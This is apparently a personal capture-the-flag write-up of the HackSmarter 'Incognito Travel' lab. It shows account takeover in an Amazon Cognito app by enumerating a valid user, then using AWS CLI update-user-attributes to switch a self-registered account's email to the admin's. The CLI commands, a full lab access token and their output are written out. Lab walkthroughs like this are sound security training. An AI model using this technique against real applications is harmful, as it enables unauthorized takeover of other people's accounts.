---
created: 2026-12-03
tags:
  - note
  - journal
  - cyber
  - cyberStuff
  - hacksmarter
title: HackSmarted - Incognito Trave
date: 2026-12-03T13:51:27.054Z
lastmod: 2026-12-03T14:26:02.366Z
---
link:https://www.hacksmarter.org/courses/10115bdd-ca15-49c4-b34c-670645fc55ab/take/incognito-travel

desc :

```
 Incognito Travel is rolling out a new authentication process for their flagship travel application. Before deploying to production, they have contracted Hack Smarter to rigorously test the new authentication flow. The target application leverages Amazon Cognito to handle its identity and access management.

Can you take over the admin's account?
```

we have a url for the initial access\
inspecting the url we see the following :\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203155305.png)\
we get a user email address already , cool\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203155439.png)\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203155543.png)\
we can see that cory@hacksmarter.hsm is a legit username , according to the error messages\
we can create an account by pressing `Request Access`\
also very important when we create the account , dont forget the password\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203155735.png)\
we can see to tokens inside the Application tab.\
we can observe that the app uses AWS cognito , which is a aws sercive that handles users creating accounts ,log in , permissions and stuff like that.\
It is quite complex behind this but it is out of the lab scope , for know we have to know that it has two main parts:User Pools and Identity Pools.

As any other service , it can also be misconfigured as presented in this article :\
https://www.cobalt.io/blog/full-account-takeover-via-aws-cognito-misconfiguration

We will follow the steps provided here for this exploatation .

Next, we retrieve the user's information from AWS Cognito.

```bash
┌──(k㉿kali)-[~]
└─ aws cognito-idp get-user --region us-east-1 --access-token eyJraWQiOiJERmZuc0JzZklxc05DTjV6V0d6TldQOU1yNU44WHIwRGd5Ky9QTjh2R1pBPSIsImFsZyI6IlJTMjU2In0.eyJzdWIiOiI5NDE4MTQwOC1iMGExLTcwNGEtNjkyOS01MWQzNGEwZjIwZDQiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xXzEzMmUxUzRzbCIsImNsaWVudF9pZCI6IjZnbnNvb244cjZqbXRxNGVrbnUyZW1mbWxlIiwib3JpZ2luX2p0aSI6ImQ0NTk3YTE0LWM3NmUtNGZhOC1hZDJmLTRiMjU4ZmUwYTcyNyIsImFjciI6InVybjpjb2duaXRvOmxvYToxIiwiZXZlbnRfaWQiOiI1MWUwZmE4YS1jNWY1LTRmY2ItOTU1ZC1jNDcwYTRkNThlMzEiLCJ0b2tlbl91c2UiOiJhY2Nlc3MiLCJzY29wZSI6ImF3cy5jb2duaXRvLnNpZ25pbi51c2VyLmFkbWluIiwiYXV0aF90aW1lIjoxNzk2MzA2MTk3LCJleHAiOjE3OTYzMDk3OTcsImlhdCI6MTc5NjMwNjE5OCwianRpIjoiZTE1NDhmYjYtMjJmMi00MDQxLTg1YzMtY2Q3NjUzZTlkZmI3IiwidXNlcm5hbWUiOiI5NDE4MTQwOC1iMGExLTcwNGEtNjkyOS01MWQzNGEwZjIwZDQifQ.KsQHlMItv_68iYxG1FXeHtC0oUCWzGrwzpnT4LgO8Nv0j4eGVAalwrhmqus-Qr8jUBnqQBa9QmCarrsiEV3S_QPuAEUcySmG9tcbfWsHqcKC8EkLXmfitWoAbZpxvqa6zblw5l-fbv3A55R6LJNuwkSXlk7RNLd-DQhvmmwgBBNrK5VmvEIuVycHi8UcgjEn6CtNgzpKzq-9GcEzT4ph4V-eZQYtGUetZMGdF1Didzox5C09k9GiwPavI3fGjJmYMxuiiefAIqVAMIZ2QMITnGdPImCihrq0lTG3zyhFiQpkgOEUjcaAZu38rH6bHp1mXuWzbLcVbOR5fmWAtJci6w
{
    "Username": "94181408-b0a1-704a-6929-51d34a0f20d4",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "someRandomAccount@gmail.com"
        },
        {
            "Name": "sub",
            "Value": "94181408-b0a1-704a-6929-51d34a0f20d4"
        }
    ]
}
```

now we will set Cory account password to our account password ,

```bash
┌──(k㉿kali)-[~]
└─ aws cognito-idp update-user-attributes \
--region us-east-1 \
--access-token $TOKEN \
--user-attributes Name=email,Value=Cory@hacksmarter.hsm
{
    "CodeDeliveryDetailsList": [
        {
            "Destination": "C***@h***",
            "DeliveryMedium": "EMAIL",
            "AttributeName": "email"
        }
    ]
}
```

now to check it

```bash
┌──(k㉿kali)-[~]
└─ aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
{
    "Username": "94181408-b0a1-704a-6929-51d34a0f20d4",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "Cory@hacksmarter.hsm"
        },
        {
            "Name": "sub",
            "Value": "94181408-b0a1-704a-6929-51d34a0f20d4"
        }
    ]
}
```

and we can log in with into cory account with our password

![](/images/blog-ul-meu/static/Pasted%20image%2020261203162323.png)\
and we got the flag\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203162555.png)\
done
